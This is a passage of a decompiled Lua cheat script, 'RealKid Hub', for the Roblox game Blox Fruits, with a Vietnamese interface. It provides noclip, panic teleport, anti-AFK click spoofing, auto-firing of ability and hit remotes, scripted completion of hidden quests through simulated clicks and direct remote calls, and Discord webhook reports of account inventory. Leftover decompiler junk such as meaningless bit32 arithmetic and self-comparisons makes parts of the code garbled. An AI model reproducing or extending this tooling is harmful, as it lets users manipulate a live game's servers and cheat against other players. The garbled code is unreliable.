			v3:AddButton({
				Name = "Join Selected Team",
				Description = "Đổi sang team đang chọn",
				Callback = function()
					pcall(function()
						v5:InvokeServer("SetTeam", getgenv().Team)
					end)
				end,
			})
			v3:AddButton({
				Name = "Turn on Low CPU",
				Description = "Giảm tải CPU, tăng FPS",
				Callback = function()
					LowCpu()
				end,
			})
			v3:AddToggle({
				Name = "Character Noclip",
				Description = "Cho nhân vật đi xuyên vật cản",
				Default = false,
				Flag = "CharacterNoclip",
				Callback = function(characterNoclip)
					_G.CharacterNoclip = characterNoclip
				end,
			})
			v3:AddToggle({
				Name = "Auto Turn on Low CPU",
				Description = "Tự bật Low CPU khi tải script",
				Default = false,
				Flag = "auto_low_cpu_once",
				Callback = function(p)
					if not p then
						return
					end

					LowCpu()
				end,
			})
			v3:AddToggle({
				Name = "Stop when got God's Chalice/Fist of Darknest",
				Description = "Dừng mọi thứ khi có chén thánh/key râu đen",
				Flag = "StopWhenChalice",
				Default = true,
				Callback = function(stopWhenChalice)
					_G.StopWhenChalice = stopWhenChalice
				end,
			})
			task.spawn(function()
				while task.wait(0.5) do
					if _G.StopWhenChalice then
						pcall(function()
							if not (GetBP("God's Chalice") or GetBP("Sweet Chalice") or GetBP("Fist of Darkness")) then
								return
							end

							_G.FarmEliteHunt = false
							_G.AutoFarmChest = false
						end)
					end
				end
			end)

			if _G.Seriality == nil then
				_G.Seriality = true
			end

			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not Boud then
							return
						end

						if not plr.Character then
							return
						end

						if not plr.Character:GetAttribute("BusoEnabled") then
							replicated.Remotes.CommF_:InvokeServer("Buso")
						end
					end)
				end
			end)
			v2 = task.spawn
			Players = bit32.band(v69, v77)
			v2(function()
				while task.wait(Sec) do
					if not _G.AutoKen then
						continue
					end

					local character = plr.Character

					if not character or not character:FindFirstChild("Humanoid") or character.Humanoid.Health <= 0 then
						continue
					end

					local kenActive = plr:GetAttribute("KenActive")
					local kenDodgesLeft = plr:GetAttribute("KenDodgesLeft") or 0

					if kenActive or not (kenDodgesLeft > 0) then
						continue
					end

					replicated.Remotes.CommE:FireServer("Ken", true)
				end
			end)
			task.spawn(function()
				while task.wait(0.2) do
					if not _G.RaceClickAutov3 then
						continue
					end

					replicated.Remotes.CommE:FireServer("ActivateAbility")
					task.wait(30)
				end
			end)
			task.spawn(function()
				while task.wait(1) do
					pcall(function()
						if not _G.RaceClickAutov4 then
							return
						end

						local character = plr.Character
						local raceEnergy = character and character:FindFirstChild("RaceEnergy")
						local raceTransformed = character and character:FindFirstChild("RaceTransformed")

						if not raceEnergy then
							return
						end

						if not (raceEnergy.Value >= 1) then
							return
						end

						if not raceTransformed then
							return
						end

						if raceTransformed.Value then
							return
						else
							local awakening = plr.Backpack:FindFirstChild("Awakening")
								or character:FindFirstChild("Awakening")

							if not awakening then
								return
							end

							awakening.RemoteFunction:InvokeServer(true)
						end
					end)
				end
			end)
			v3:AddToggle({
				Name = "Panic Mode",
				Description = "Chế độ an toàn",
				Default = false,
				Flag = "SafeMode",
				Callback = function(safemode)
					_G.Safemode = safemode
				end,
			})
			v2 = v56 + 293252170
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not _G.Safemode then
							return
						end

						if plr.Character.Humanoid.Health / plr.Character.Humanoid.MaxHealth * 100 < Num_self then
							shouldTween = true
							_tp(plr.Character.HumanoidRootPart.CFrame * CFrame.new(0, 500, 0))
						else
							shouldTween = false
						end
					end)
				end
			end)
			v3:AddToggle({
				Name = "Anti AFK",
				Description = "Chống AFK",
				Default = true,
				Flag = "AntiAFK",
				Callback = function(antiAFK)
					_G.AntiAFK = antiAFK
				end,
			})
			plr.Idled:Connect(function()
				if not _G.AntiAFK then
					return
				end

				vim2:Button2Down(Vector2.new(0, 0), workspace.CurrentCamera.CFrame)
				task.wait(1)
				vim2:Button2Up(Vector2.new(0, 0), workspace.CurrentCamera.CFrame)
			end)
			v3:AddToggle({
				Name = "Remove Hit VFX",
				Description = "Xóa hiệu ứng đánh",
				Default = false,
				Flag = "RemoveHitVFX",
				Callback = function(distroyHit)
					_G.DistroyHit = distroyHit
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					if _G.DistroyHit then
						pcall(function()
							local v86 = { "SlashHit", "CurvedRing", "SwordSlash", "SlashTail" }

							for _, child in pairs(workspace._WorldOrigin:GetChildren()) do
								if table.find(v86, child.Name) then
									child:Destroy()
								end
							end
						end)
					end
				end
			end)
			v3:AddToggle({
				Name = "Remove Death & Respawn VFX",
				Description = "Xóa hiệu ứng ngỏm và hồi sinh",
				Default = false,
				Flag = "RemoveDeathRespawnVFX",
				Callback = function(p)
					RDeath = p
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if not RDeath then
							return
						end

						if replicated.Effect.Container:FindFirstChild("Death") then
							replicated.Effect.Container.Death:Destroy()
						end

						if not replicated.Effect.Container:FindFirstChild("Respawn") then
							return
						end

						replicated.Effect.Container.Respawn:Destroy()
					end)
				end
			end)
			v3:AddToggle({
				Name = "Disable Notify",
				Description = "Tắt thông báo hạ quái",
				Default = false,
				Flag = "DisableNotify",
				Callback = function(p)
					RemoveDamage = p
				end,
			})
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if RemoveDamage then
							replicated.Assets.GUI.DamageCounter.Enabled = false
							local notifications = plr.PlayerGui.Notifications
							local farmBlazeEM = _G.FarmBlazeEM == true

							if farmBlazeEM then
								notifications.Enabled = farmBlazeEM
								return
							end

							local autoCyborg = _G.AutoCyborg == true

							if autoCyborg then
								notifications.Enabled = autoCyborg
								return
							end

							local autoTrialRace = _G.AutoTrialRace == true

							if autoTrialRace then
								notifications.Enabled = autoTrialRace
							else
								notifications.Enabled = _G.ResetAfterTrial == true
							end
						else
							replicated.Assets.GUI.DamageCounter.Enabled = true
							plr.PlayerGui.Notifications.Enabled = true
						end
					end)
				end
			end)
			v3 = v32:MakeTab({ Title = "Discord Webhook", Icon = "bell" })
			v3:AddSection("Webhook settings")
			v3:AddTextBox({
				Name = "Webhook URL",
				Description = "Dán URL webhook Discord",
				Default = "",
				Placeholder = "https://discord.com/api/webhooks/...",
				Flag = "discord_webhook_url",
				Callback = function(discordWebhookURL)
					_G.DiscordWebhookURL = discordWebhookURL
				end,
			})
			v3:AddDropdown({
				Name = "Chế độ ping Discord",
				Options = { "Không ping", "Discord ID", "Everyone" },
				Default = "Không ping",
				Flag = "discord_ping_mode",
				Callback = function(discordPingMode)
					_G.DiscordPingMode = discordPingMode
				end,
			})
			v3:AddTextBox({
				Name = "Discord User ID",
				Description = "Chỉ nhập ID dạng số khi chọn Discord ID",
				Default = "",
				Placeholder = "ID người nhận",
				Flag = "discord_ping_id",
				Callback = function(discordPingID)
					_G.DiscordPingID = discordPingID
				end,
			})

			thread2 = function(p, fields, value)
				local request = request
					or http_request
					or syn and syn.request
					or http and http.request
					or fluxus and fluxus.request
				local discordWebhookURL = _G.DiscordWebhookURL

				if request and discordWebhookURL and discordWebhookURL ~= "" then
					local v86 = {}
					v86.username = "RealKid Hub"
					v86.avatar_url = "https://tr.rbxcdn.com/180DAY-d5470ba3b1b29648c7ac8e16fb89ce36/150/150/Image/Png/noFilter"
					local v88 = {}
					v88.title = value or "RealKid Hub Notification"
					v88.color = 39423
					v88.thumbnail = {
						url = "https://tr.rbxcdn.com/180DAY-d5470ba3b1b29648c7ac8e16fb89ce36/150/150/Image/Png/noFilter",
					}
					v88.description = "**Theo dõi phiên chơi**\nTài khoản: ||" .. plr.Name .. "||"

					if not fields then
						local v89 = {
							name = "Thông báo",
							value = "```" .. p .. "```",
							inline = false,
						}
						local v90 = { name = "Sea / Place" }
						v90.value = tostring(World3 and 3 or World2 and 2 or 1) .. " / `" .. game.PlaceId .. "`"
						v90.inline = true
						fields = {
							v89,
							v90,
							{
								name = "Server",
								value = "`" .. game.JobId .. "`",
								inline = false,
							},
						}
					end

					v88.fields = fields
					v88.footer = { text = "RealKid Hub" }
					v88.timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
					v86.embeds = { v88 }

					if _G.DiscordPingMode == "Discord ID" then
						local discordPingID = tostring(_G.DiscordPingID or "")

						if not discordPingID:match("^%d+$") then
							return false, "Discord User ID phải chỉ gồm chữ số"
						end

						v86.content = "<@" .. discordPingID .. ">"
						v86.allowed_mentions = {
							users = { discordPingID },
						}
					elseif _G.DiscordPingMode == "Everyone" then
						v86.content = "@everyone"
						v86.allowed_mentions = {
							parse = { "everyone" },
						}
					end

					local success, response = pcall(function()
						return request({
							Url = discordWebhookURL,
							Method = "POST",
							Headers = { ["Content-Type"] = "application/json" },
							Body = HttpService:JSONEncode(v86),
						})
					end)
					local v89 = success
						and type(response) == "table"
						and (response.StatusCode == 200 or response.StatusCode == 204)
					local message = not success and tostring(response)

					if message then
						return v89, message
					end

					local tostring = tostring

					if type(response) ~= "table" then
						return v89, "HTTP " .. tostring("không rõ")
					end

					local statusCode = response.StatusCode

					if not statusCode then
						return v89, "HTTP " .. tostring("không rõ")
					end

					return v89, "HTTP " .. tostring(statusCode)
				end

				return false, "Chưa nhập URL webhook hoặc executor không hỗ trợ request"
			end

			local function v375(list)
				table.sort(list)
				local v86 = {}
				local v87 = 0

				for i, item in ipairs(list) do
					if v87 + #item + 1 > 940 then
						v86[#v86 + 1] = "… còn " .. #list - i + 1 .. " mục khác"
						break
					end

					v86[#v86 + 1] = item
					v87 = v87 + #item + 1
				end

				if #v86 ~= 0 then
					return "```\n" .. table.concat(v86, "\n") .. "\n```"
				end

				v86[1] = "Không có"
				return "```\n" .. table.concat(v86, "\n") .. "\n```"
			end

			v272 = function(name)
				for _, v86 in ipairs(GetInventory(true)) do
					if v86.Type == "Blox Fruit" and v86.Name == name then
						local quality = v185(v86)
						local rarity = quality and quality.Rarity

						if not rarity then
							return false
						end

						if not table.find(_G.WebhookFruitRarities or {}, rarity) then
							return false
						end

						return thread2(
							"🍎 Đã cất trái: " .. name .. "\nĐộ hiếm: " .. rarity,
							nil,
							"RealKid Hub • Trái đã cất"
						)
					end
				end
			end

			local function v376()
				local data = plr:FindFirstChild("Data")

				if not data then
					return false, "Dữ liệu nhân vật chưa tải"
				end

				local commF_ = replicated.Remotes.CommF_
				local character = plr.Character
				local v86 = if character and character:FindFirstChild("RaceTransformed")
					then "V4"
					elseif commF_:InvokeServer("Wenlocktoad", "1") == -2 then "V3"
					elseif commF_:InvokeServer("Alchemist", "1") == -2 then "V2"
					else "V1"
				local value = data.DevilFruit.Value
				local v87 = (value == "" or not value) and "Không có" or value
				local v88 = value ~= "" and GetBP(value)

				if v88 and v88:FindFirstChild("Level") then
					v87 ..= " | Mastery " .. v88.Level.Value
				end

				if value ~= "" then
					local v89 = commF_:InvokeServer("getAwakenedAbilities")
					local v90 = {}

					if type(v89) == "table" then
						for k, v91 in pairs(v89) do
							if type(v91) == "table" and v91.Awakened then
								v90[#v90 + 1] = tostring(k)
							end
						end
					end

					table.sort(v90)

					if #v90 > 0 then
						v87 ..= "\nĐã thức tỉnh: " .. table.concat(v90, ", ")
					end
				end

				local v89 = {}

				for _, v90 in ipairs({
					"Superhuman",
					"Death Step",
					"Sharkman Karate",
					"Electric Claw",
					"Dragon Talon",
					"Godhuman",
					"Sanguine Art",
				}) do
					if commF_:InvokeServer(v175[v90].BuyCommand, true) == 1 then
						v89[#v89 + 1] = v90
					end
				end

				local nameSet = {}
				local names = {}
				local v90 = {}

				for _, v91 in ipairs(GetInventory()) do
					if nameSet[v91.Name] then
						continue
					end

					nameSet[v91.Name] = true

					if v91.Type == "Blox Fruit" then
						local price = tonumber(v91.Price)

						if price and price >= 1000000 then
							names[#names + 1] = v91.Name
						end
					elseif v91.Type ~= "Melee" then
						local quality = v185(v91)

						if quality then
							local rarityValue = tonumber(quality.RarityValue)

							if rarityValue and rarityValue >= 3 then
								local v93 = #v90 + 1
								local name = v91.Name
								local count = v91.Count
								local v94 = if count then count > 1 and " x" .. v91.Count else false
								v90[v93] = name .. (v94 or "")
							end
						end
					end
				end

				local v91 = {
					name = "Nhân vật",
					value = "```Level: " .. data.Level.Value .. "\nTộc: " .. data.Race.Value .. " " .. v86 .. "```",
					inline = true,
				}
				local v92 = {
					name = "Trái đang dùng",
					value = "```" .. v87 .. "```",
					inline = true,
				}
				local v93 = { name = "Võ nâng cao đã mở", value = v375(v89), inline = false }
				local v94 = {
					name = "Trái trong kho từ 1.000.000 Beli",
					value = v375(names),
					inline = false,
				}
				local v95 = {
					name = "Vật phẩm Legendary / Mythical",
					value = v375(v90),
					inline = false,
				}
				local v96 = { name = "Sea / Place" }
				v96.value = tostring(World3 and 3 or World2 and 2 or 1) .. " / `" .. game.PlaceId .. "`"
				v96.inline = true
				local v97 = {
					v91,
					v92,
					v93,
					v94,
					v95,
					v96,
					{
						name = "Server",
						value = "`" .. game.JobId .. "`",
						inline = false,
					},
				}
				return thread2(nil, v97, "RealKid Hub • Báo cáo tài khoản")
			end

			local v377 = 0
			v3:AddSection("Account reports")
			v179 = {
				Name = "Account Profile Alert",
				Description = "Gửi báo cáo tài khoản mỗi 5 phút",
				Default = false,
				Flag = "discord_notice_profile",
			}
			local v378 = (v77 - 4179644775) % 4294967296

			callback2 = function(webhookProfile)
				_G.WebhookProfile = webhookProfile

				if v378 + 203038895 == 173727859 then
					local v87 = v378
					v378 = bit32.bxor(v87, 4010326855)

					if not webhookProfile then
						return
					end

					v377 = 0
				else
					if not webhookProfile then
						return
					end

					v377 = 0
				end
			end

			callback3 = Players + 478667442
			Players = v378
			v378 = bit32.bxor(Players, callback3)
			v179.Callback = callback2
			v3:AddToggle(v179)
			v3:AddButton({
				Name = "Gửi báo cáo tài khoản ngay",
				Description = "Kiểm tra thông tin và giao diện báo cáo",
				Callback = function()
					local success, result, v89 = pcall(v376)
					local notify = v32.Notify
					local v91 = { Title = "Báo cáo tài khoản" }

					if success and result then
						v91.Content = "Đã gửi báo cáo tới Discord"
					else
						v91.Content = "Gửi thất bại: " .. tostring(success and v89 or result)
					end

					v91.Duration = 5
					notify(v32, v91)
				end,
			})
			v3:AddToggle({
				Name = "Stored Fruit Alert",
				Description = "Báo khi Auto Store Fruits cất trái thành công",
				Default = false,
				Flag = "discord_notice_stored_fruit",
				Callback = function(webhookStoreFruit)
					_G.WebhookStoreFruit = webhookStoreFruit
				end,
			})
			v3:AddDropdown({
				Name = "Rarity trái cần thông báo",
				Options = { "Common", "Uncommon", "Rare", "Legendary", "Mythical" },
				MultiSelect = true,
				Default = { "Common", "Uncommon", "Rare", "Legendary", "Mythical" },
				Flag = "discord_fruit_rarities",
				Callback = function(webhookFruitRarities)
					_G.WebhookFruitRarities = webhookFruitRarities
				end,
			})
			task.spawn(function()
				while task.wait(1) do
					if not (_G.WebhookProfile and tick() - v377 >= 300) then
						continue
					end

					v377 = tick()
					local success, result, v89 = pcall(v376)
					local v90 = if success then not result else not success

					if v90 then
						warn("[Webhook] Báo cáo tài khoản:", success and v89 or result)
					end
				end
			end)
			v3:AddSection("Event alerts")
			v3:AddToggle({
				Name = "Prehistoric Island Alert",
				Description = "Gửi Discord khi Prehistoric Island xuất hiện",
				Default = false,
				Flag = "discord_notice_prehistoric",
				Callback = function(webhookPrehistoric)
					_G.WebhookPrehistoric = webhookPrehistoric
				end,
			})
			v3:AddToggle({
				Name = "Frozen Dimension Alert",
				Description = "Gửi Discord khi Frozen Dimension xuất hiện",
				Default = false,
				Flag = "discord_notice_frozen",
				Callback = function(webhookFrozen)
					_G.WebhookFrozen = webhookFrozen
				end,
			})
			v3:AddToggle({
				Name = "Mirage Island Alert",
				Description = "Gửi Discord khi Mirage Island xuất hiện",
				Default = false,
				Flag = "discord_notice_mirage",
				Callback = function(webhookMirage)
					_G.WebhookMirage = webhookMirage
				end,
			})
			v3:AddToggle({
				Name = "Spy Ready Alert",
				Description = "Báo khi Spy hết cooldown để tiếp tục săn Leviathan",
				Default = false,
				Flag = "discord_notice_spy",
				Callback = function(webhookSpyReady)
					_G.WebhookSpyReady = webhookSpyReady
				end,
			})
			local v379 = {}
			task.spawn(function()
				while task.wait(1) do
					pcall(function()
						local map = workspace:FindFirstChild("Map")
						local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
						local locations = worldOrigin and worldOrigin:FindFirstChild("Locations")
						local v90 = {
							{
								"prehistoric",
								_G.WebhookPrehistoric,
								map and map:FindFirstChild("PrehistoricIsland"),
								"🏝️ Prehistoric Island đã xuất hiện.",
							},
							{
								"frozen",
								_G.WebhookFrozen,
								locations and locations:FindFirstChild("Frozen Dimension"),
								"❄️ Frozen Dimension đã xuất hiện.",
							},
							{
								"mirage",
								_G.WebhookMirage,
								map and map:FindFirstChild("MysticIsland"),
								"🌙 Mirage Island đã xuất hiện.",
							},
						}

						for _, v91 in ipairs(v90) do
							if v91[3] and not v379[v91[1]] then
								local v92 = v91[1]
								v379[v92] = true

								if v91[2] then
									local v93 = v91[4]
									thread2(v93)
								end
							elseif not v91[3] then
								local v92 = v91[1]
								v379[v92] = false
							end
						end
					end)
				end
			end);
			(function()
				local modules = replicated:WaitForChild("Modules")
				replicated:WaitForChild("Remotes")
				modules:WaitForChild("Net")
				modules:WaitForChild("Net"):WaitForChild("RE/ShootGunEvent")
			end)()
			v3 = (v2 + 164708973) % 4294967296

			if v3 == v3 then
				Players = v3 - v3 % 1
			end

			task.wait()
			getgenv().IsScriptLoading = false
			v32:Notify({
				Title = "Script Đã Tải Xong",
				Content = "Thank For Used RealKid Hub",
				Image = "rbxassetid://96220014754961",
				Duration = 5,
			})
			task.spawn(function()
				for _, v90 in pairs(getgenv().PendingConfigCallbacks or {}) do
					v90()
				end

				local getgenv = getgenv()
				getgenv.PendingConfigCallbacks = nil
			end);
			(bit32.band)(nil, 4294967295)
		end
	else
		local v380 = replicated.Modules.Net:WaitForChild("RF/RequestBonusMomentReplication")
		replicated.Modules.Net:WaitForChild("RF/RequestNextRaidHint")
		local v381 = require(replicated.Controllers.BonusMomentsController)
		local v382 = require(replicated.DialogueController)
		local v383 = require(replicated.ClientComponents.PodiumClient)
		Players = replicated.Remotes:WaitForChild("BonusMomentsRemoteEvent")
		task.spawn(function()
			while task.wait(3) do
				pcall(function()
					local v41 = v380:InvokeServer({ Type = "GetMomentProgress" })
					local count = 0

					for k, v42 in pairs(v41.Data) do
						local v43 = v42 == true

						if not v43 then
							v43 = type(v42) == "table" and v42.Completed == true
						end

						if v43 and k:sub(1, 5) == "Sea1/" then
							count += 1
						end
					end

					v184:SetDesc(("Hoàn thành: %d/39"):format(count))
				end)
			end
		end)
		local v384 = {}
		local v385 = {}
		local v386 = {}
		local v387 = {}
		v387["One Last Eruption"] = {}
		v387["Echoes Through the Clouds"] = {}
		v387["Crowd Favorite"] = {}
		v387["Temple Intel"] = {}
		v387["Unexpected Guest"] = {}
		v387["The Clown's Jewels"] = {}
		v387["X Marks The Spot"] = {}
		v387["Early Access"] = {}
		v387["Tavern Brawl"] = {}
		v387.TurnedIn = {
			Crowd = false,
			Unexpected = false,
			Clown = false,
			Eruption = false,
			Early = false,
			Temple = false,
		}
		v387.Scheduler = { Started = 0, Skipped = {}, Checked = {} }
		local v388 = {}

		local function v389(key, input): boolean
			if not _G.AutoHiddenQuest then
				return false
			end

			if not v388[key] then
				local v43 = v15()

				if not v43 then
					_tp(input)
					return false
				end

				if not ((v43.Position - input.Position).Magnitude > 10) then
					v388[key] = true
					return true
				end

				_tp(input)
				return false
			end

			return true
		end

		local function v390(input, internalName): boolean
			if not _G.AutoHiddenQuest then
				return false
			end

			local v43 = v15()

			if internalName == "FishmanKarateTeacher" then
				print("[Fishman Karate] TurnIn Distance=" .. tostring(v43 and (v43.Position - input.Position).Magnitude) .. " | LocalTurnedIn=" .. tostring(false))
			end

			if not v43 then
				_tp(input)
				return false
			end

			local magnitude = (v43.Position - input.Position).Magnitude

			if not ((internalName == "FishmanKarateTeacher" and 50 or 10) < magnitude) then
				local v44 = replicated.Modules.Net["RF/BonusMomentsGuide"]:InvokeServer(
					"InteractQuestGiver",
					internalName
				)

				if internalName == "FishmanKarateTeacher" then
					print("[Fishman Karate] InteractQuestGiver Result=" .. tostring(v44) .. " | Type=" .. typeof(v44))
				end

				replicated.Modules.Net["RE/RobloxAnalytics"]:FireServer({
					InternalName = internalName,
					Context = "SpokeToNPC",
					CompassTargetTracked = false,
				})
				return true
			end

			_tp(input)
			return false
		end

		local function skipHiddenDialogue(value)
			local dialogueGui = plr.PlayerGui:FindFirstChild("DialogueGui")

			if not dialogueGui then
				return
			end

			for _, button in ipairs(dialogueGui:GetDescendants()) do
				local v43 = button:IsA("TextButton") and button.Name == "Button"

				if v43 then
					if value then
						v43 = string.find(string.lower(button.Parent.Name), string.lower(value), 1, true)
					else
						v43 = not value
					end
				end

				if v43 and button:IsDescendantOf(dialogueGui) then
					local v44 = button.AbsolutePosition + button.AbsoluteSize / 2
					vim1:SendMouseButtonEvent(v44.X, v44.Y, 0, true, game, 1)
					vim1:SendMouseButtonEvent(v44.X, v44.Y, 0, false, game, 1)
					return "option"
				end
			end

			if not v382.Active then
				return
			end

			for _, button in ipairs(dialogueGui:GetDescendants()) do
				if button:IsA("TextButton") and button.Name == "PageButton" then
					local v43 = button.AbsolutePosition + button.AbsoluteSize / 2
					vim1:SendMouseButtonEvent(v43.X, v43.Y, 0, true, game, 1)
					vim1:SendMouseButtonEvent(v43.X, v43.Y, 0, false, game, 1)
					return "page"
				end
			end
		end

		v32.SkipHiddenDialogue = skipHiddenDialogue
		Players.OnClientEvent:Connect(function(key, p, ...)
			local v43 = { ... }

			if key == "Frozen Defense" or key == "Fortress Under Fire" then
				print("[Secret Event Test] Event | Quest=" .. key .. " | Name=" .. tostring(p) .. " | Arg1=" .. tostring(v43[1]) .. " | Arg2=" .. tostring(v43[2]) .. " | Arg3=" .. tostring(v43[3]))

				for i, v44 in ipairs(v43) do
					if type(v44) ~= "table" then
						continue
					end

					for k, v45 in pairs(v44) do
						print("[Secret Event Test] " .. key .. " | Arg" .. i .. "[" .. tostring(k) .. "]=" .. tostring(v45))
					end
				end
			end

			for _, v44 in ipairs(v387.Routes or {}) do
				local v45 = v44.hint and v44.path:match("([^/]+)$") == key

				if v45 then
					if p ~= "SetActive" or v43[1] ~= true then
						v45 = table.find({
							"Hit",
							"WireHit",
							"RockHit",
							"RockDestroyed",
							"FissureHit",
							"Destroyed",
							"Finale",
							"BossAwakening",
							"Awakened",
							"Breach",
							"Note",
							"Echo",
							"TorchesLit",
						}, p)

						if not v45 then
							continue
						end
					end

					v387.Scheduler.Skipped[v44.path] = nil

					if v387.Scheduler.Current ~= v44.path then
						break
					end

					v387.Scheduler.Started = tick()
					break
				elseif v45 then
					v387.Scheduler.Skipped[v44.path] = nil

					if v387.Scheduler.Current ~= v44.path then
						break
					end

					v387.Scheduler.Started = tick()
					break
				end
			end

			local v44 = v43[1]

			if p == "Loaded" or p == "SetActive" or p == "Completed" then
				for _, v45 in ipairs(v387.Routes or {}) do
					if v45.event and v45.path:match("([^/]+)$") == key then
						local v46 = v381.GetLoadedMoments()[key]
						print("[Secret Quest] Event=" .. v45.path .. " | " .. p .. " | Value=" .. tostring(v43[1]) .. " | Loaded=" .. tostring(v46 ~= nil) .. " | Active=" .. tostring(v46 and v46.Active))

						if p ~= "SetActive" or v43[1] ~= true then
							break
						end

						v387.Scheduler.Skipped[v45.path] = nil
						break
					end
				end
			end

			if key == "Chef's Kiss" and p ~= "Completed" and p == "SetActive" then
				local _ = v43[1]
			end

			if key == "Electric Fighting Teacher" then
				local part = v43[1]

				if p == "Charge" and typeof(part) == "Instance" and part:IsA("BasePart") then
					v384[part] = true
				elseif p == "Split" and part == nil and type(v43[2]) == "table" then
					for _, part2 in ipairs(v43[2]) do
						if typeof(part2) ~= "Instance" or not part2:IsA("BasePart") or table.find(v385, part2) then
							continue
						end

						table.insert(v385, part2)
					end
				elseif p == "Pop" then
					local index = table.find(v385, part)

					if index then
						table.remove(v385, index)
					end
				elseif p == "Discharge" or p == "Break" then
					v384[part] = nil

					if part == nil then
						local _ = #v385
					end
				elseif p == "Clear" then
					table.clear(v384)
					table.clear(v385)
				end
			end

			local v45 = v387[key]

			if v45 then
				if p == "SetActive" then
					v45.active = v43[1] == true
				elseif p == "Completed" then
					v45.active = false
				end

				if key == "One Last Eruption" then
					if p == "Loaded" or p == "Completed" then
						v45.spots = nil
						v45.destroyed = nil
						v45.open = nil
					elseif p == "Setup" and type(v43[1]) == "table" then
						v45.spots = {}

						for k, value in pairs(v43[1]) do
							if not (type(k) == "number" and typeof(value) == "CFrame") then
								continue
							end

							v45.spots[k] = value
						end
					elseif p == "State" and type(v43[2]) == "table" and type(v43[3]) == "table" then
						local open = v43[1] == true
						local destroyed = v43[2]
						v45.open = open
						v45.destroyed = destroyed
					elseif p == "Destroyed" and type(v43[1]) == "number" then
						v45.destroyed = v45.destroyed or {}
						v45.destroyed[v43[1]] = true
					end
				elseif key == "Echoes Through the Clouds" then
					if p == "Listen" and type(v43[1]) == "table" then
						local round = { notes = v43[1], start = v43[2], beat = v43[3] }
						round.good = tonumber(v43[5]) or 0.38
						v45.round = round
						v45.listen = tick()
						v45.finishing = false
					elseif p == "Note" and v45.round then
						if v43[2] == true then
							v45.round.hit = v43[7]
						else
							v45.round = nil
						end
					elseif p == "Finale" then
						v45.round = nil
						v45.finishing = true
					else
						local finishing

						if p == "Witness" then
							v45.round = nil
							finishing = true
							v45.finishing = finishing
						elseif p == "SetActive" then
							v45.round = nil

							if v43[1] == true then
								finishing = false
								v45.finishing = finishing
							end
						end
					end
				elseif key == "Tavern Brawl" then
					if p == "BrawlersDefeated" then
						v45.defeated = true
					end
				elseif key == "Crowd Favorite" then
					if p == "ShowTarget" then
						v45.target = v43[1]
					elseif p == "Hit" then
						v45.fill = v43[2]
					end
				elseif key == "Temple Intel" then
					if p == "Reveal" then
						v45.revealed = tick()
						v45.solved = v43[2] == true
					elseif p == "Storm" then
						v45.storm = v43[1] == true
					elseif p == "Clear" or p == "Dropped" then
						v45.storm = false
						v45.solved = false
						v45.carrying = false
					end
				else
					local v46

					if key == "Unexpected Guest" then
						if p == "Cleared" then
							v45.cleared = true
						elseif p == "VaultGuards" then
							v45.guards = true
						elseif p == "ArchOpen" then
							v45.guards = true
						else
							local v47

							if p == "AmbushCleared" then
								v47 = "ambushCleared"
								v45[v47] = true
							elseif p == "VaultOpened" then
								v47 = "vaultOpened"
								v45[v47] = true
							elseif p == "DoorSealed" then
								table.clear(v45)
							else
								v46 = p == "Occupants"

								if v46 then
									table.clear(v45)
								end
							end
						end
					elseif key == "The Clown's Jewels" then
						if p == "CloudStruck" then
							v45.chest = typeof(v43[2]) == "CFrame" and v43[2].Position or nil
							v45.ready = nil
							v45.provoked = nil
						elseif p == "Restore" then
							v45.chest = typeof(v43[1]) == "CFrame" and v43[1].Position or v45.chest
						elseif p == "ChestReady" then
							v45.ready = typeof(v43[1]) == "CFrame" and v43[1].Position or nil
						elseif p == "Reset" then
							table.clear(v45)
						else
							v46 = p == "Setup"

							if v46 then
								table.clear(v45)
							end
						end
					elseif key == "X Marks The Spot" then
						if p == "State" then
							v45.stage = v43[1]
							v45.target = typeof(v43[2]) == "CFrame" and v43[2].Position or nil
							v45.piece = typeof(v43[5]) == "CFrame" and v43[5].Position or nil
						elseif p == "Setup" or p == "MapDropped" then
							local v47 = p == "Setup" and v43[1] or v43[2]
							v45.pickup = typeof(v47) == "CFrame" and v47.Position or v45.pickup
						end
					end
				end
			end

			if key == "Battle Plans" and (p == "SetActive" or p == "Completed") then
				if p ~= "SetActive" then
				end
			elseif key == "King's Apprentice" and p == "Interact" then
				return
			else
				if key ~= "Legendary Creator Statues" then
					return
				end

				if p == "SetActive" and v44 then
					table.clear(v386)
				end

				if p ~= "PodiumLit" then
					return
				end

				if typeof(v44) ~= "Instance" then
					return
				end

				local v46 = v383:FromInstance(v44)

				if not v46 then
					return
				end

				local podiumType = v46.PodiumType
				v386[podiumType] = true
			end
		end)
		v387.Handlers = (function()
			local CollectionService = game:GetService("CollectionService")
			local Net = require(replicated.Modules.Net)

			local function fn(ancestor, p, p2, p3)
				local v43
				local v44

				for _, part in ipairs(CollectionService:GetTagged("M1HitRegistry")) do
					local v45 = part:IsA("BasePart") and part.Parent

					if v45 then
						if p3 then
							v45 = part.Transparency < 1
						else
							v45 = not p3
						end
					end

					if v45 then
						local v46 = if ancestor then part == ancestor else not ancestor
						v45 = v46 or part:IsDescendantOf(ancestor)
					end

					if v45 then
						if p then
							v45 = (part.Position - p).Magnitude <= p2
						else
							v45 = not p
						end
					end

					if not v45 then
						continue
					end

					local v46 = v15()
					local magnitude = v46 and (v46.Position - part.Position).Magnitude or 1e999

					if not (not v43 or magnitude < v43) then
						continue
					end

					v44 = part
					v43 = magnitude
				end

				return v44
			end

			local function fn2(instance, value): boolean
				if not instance then
					return false
				end

				if not instance.Parent then
					return false
				end

				local v43 = v15()

				if v387.Scheduler.Current == "Sea1/Frozen Village/Frozen Defense" then
					print("[Frozen Defense] Hit | Part=" .. instance:GetFullName() .. " | Distance=" .. tostring(v43 and (v43.Position - instance.Position).Magnitude) .. " | Action=" .. (v43 and ((v43.Position - instance.Position).Magnitude > 50 and "Move" or "SendRemote") or "Move") .. " | Tool=" .. tostring(plr.Character and plr.Character:FindFirstChildOfClass("Tool")))
				end

				if v43 and not ((v43.Position - instance.Position).Magnitude > 50) then
					weaponSc(value or "Melee")
					replicated.Modules.Net["RE/RegisterAttack"]:FireServer(0.1)
					Net:RemoteEvent("RegisterHit", true):FireServer(instance)

					if v387.Scheduler.Current ~= "Sea1/Frozen Village/Frozen Defense" then
						return true
					end

